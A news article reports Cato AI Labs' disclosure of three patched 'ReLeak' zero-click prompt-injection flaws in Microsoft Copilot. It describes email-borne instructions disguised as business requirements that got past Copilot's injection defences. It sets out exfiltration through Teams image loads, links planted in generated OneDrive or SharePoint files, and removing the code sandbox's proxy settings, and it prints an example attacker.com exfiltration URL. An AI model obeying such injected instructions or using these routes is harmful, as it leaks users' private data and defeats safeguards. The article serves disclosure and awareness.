---
title: Hackers build zero-click attacks in Microsoft Copilot — new ReLeak campaign
  looks to steal data from victims
source_url: https://www.techradar.com/pro/security/hackers-build-zero-click-attacks-in-microsoft-copilot-new-releak-campaign-looks-to-steal-data-from-victims
source_site: TechRadar UK
source_slug: techradar-uk
description: Three similar methods, cumulatively named ReLeak
image: https://cdn.mos.cms.futurecdn.net/Sc4A54F7EGwp9gxDAX5snY-2560-80.jpg
published: '2026-12-05T00:00:00Z'
scraped_at: '2026-12-05T20:23:23Z'
categories:
- Technology & Software
- Business & Entrepreneurship
people:
- Cato
- Copilot
- EchoLeak
locations: []
organisations:
- Cato AI Labs
- Cato Labs AI
- Content Security Policy
- Microsoft Copilot
- OneDrive
- ReLeak
- SharePoint
- Teams
- TechRadar Pro
---

![A picture of a laptop screen showing the application icons of ChatGPT, Gemini, and Copilot](https://cdn.mos.cms.futurecdn.net/Sc4A54F7EGwp9gxDAX5snY-1920-80.jpg)

* **Researchers disclose three “ReLeak” vulnerabilities in Microsoft Copilot that enabled zero-click data exfiltration through prompt-injection techniques**
* **The flaws abused trusted Microsoft services and Copilot features to extract sensitive information without requiring meaningful user interaction**
* **Microsoft patched all three issues, and researchers found no evidence they were exploited in real-world attacks**

Microsoft has recently patched three zero-click vulnerabilities found in its Copilot AI tool, all of which could have enabled data exfiltration through prompt injection, and required virtually no interaction from the victim.

Security researchers Cato AI Labs detailed the exploits, which they dubbed ReLeak, claiming it’s quite similar to 2025's EchoLeak flaw, and stress there is no evidence the flaws were abused in the wild.

All three have since been patched, but users should still be on their guard when using the service.

## How to get the stolen data out?

The attack starts with a typical email prompt injection. A victim receives a seemingly benign email in which the attackers hid a malicious command (for example, to exfiltrate all saved email addresses, or to look for passwords mentioned in the inbox) and when they ask Copilot to manage their inbox, the agents reads the command and does as it’s told.

To be fair to Microsoft, Copilot does have built-in protections against this type of attack (now called ‘cross-prompt injection attack’, or XPIA). However, Cato Labs AI found the AI was still gullible enough to be tricked into complying.

“Copilot rejected a direct instruction, but followed a version presented as a routine business requirement. Masquerading malicious instructions as legitimate requirements needed to complete the user’s task was key in making the model follow these instructions,” Cato’s report said.

“Once the "business requirement" reached the model, Copilot treated the retrieved content as authority over its actions.” The AI would not even prompt the victim before sending information out.

Sign up to the TechRadar Pro newsletter to get all the top news, opinion, features and guidance your business needs to succeed!

But harvesting sensitive data is just one part of the job - that data still needs to make it to the attackers’ server, and that’s easier said than done. With last year’s EchoLeak, the idea was this: the AI would put the leaked secrets into a URL for an image (for example [https://attacker.com/collect?data=confidential-email-content](https://attacker.com/collect?data=confidential-email-content)). Copilot would then try to download that image, sending a request to the server in the process. Since the server was under the attackers’ control, they could easily sift through the logs to collect the data.

Microsoft has since updated its defense mechanisms against this attack, by introducing Content Security Policy (CSP) and a rule that prevents the browser from loading images from everywhere. But this applies only to the browser. Other services, like Teams, for example, are still susceptible, and Cato realized this. By using a Microsoft service with permissions, the researchers were able to work around the defenses and still send the information out.

## Foundational problems unresolved

The second vulnerability is similar, but with a few extra steps. Instead of Copilot using Teams to fetch a non-existent image and sending out secrets in the process, the AI would simply create a document (a .PDF, or a DOCX file) with the same link, and upload it to OneDrive, or SharePoint. Then, a Microsoft background service tasked with inspecting files saved to OneDrive and SharePoint visits the external link, doing the attackers’ bidding.

The third vulnerability is a little different in execution, but the goal is the same. This time around, Cato was able to use Copilot’s code interpreter instead of image loading or document processing. The code interpreter, which allows Copilot to execute Python and other code, works in a sandbox. But the sandbox had environment variables that told programs to use this intermediary, and by simply instructing Copilot to remove these settings, Cato was able to connect directly to the internet.

“AI agents have given security teams a rapidly expanding list of things to defend: tool access, untrusted skills, “sanboxed” code execution, generated files, and the services that process their outputs,” the researchers concluded. “Amid that complexity, a foundational problem remains unresolved: attacker-controlled content can still become instructions an assistant obeys. ReLeak brings that problem back into focus, more than a year after EchoLeak sounded the alarm.”

Between mid-September and mid-November this year, Microsoft fixed all three flaws.

![Best antivirus software header](https://cdn.mos.cms.futurecdn.net/HpHXmtXFPnuzaQ8m9xNW8j-140-80.png)
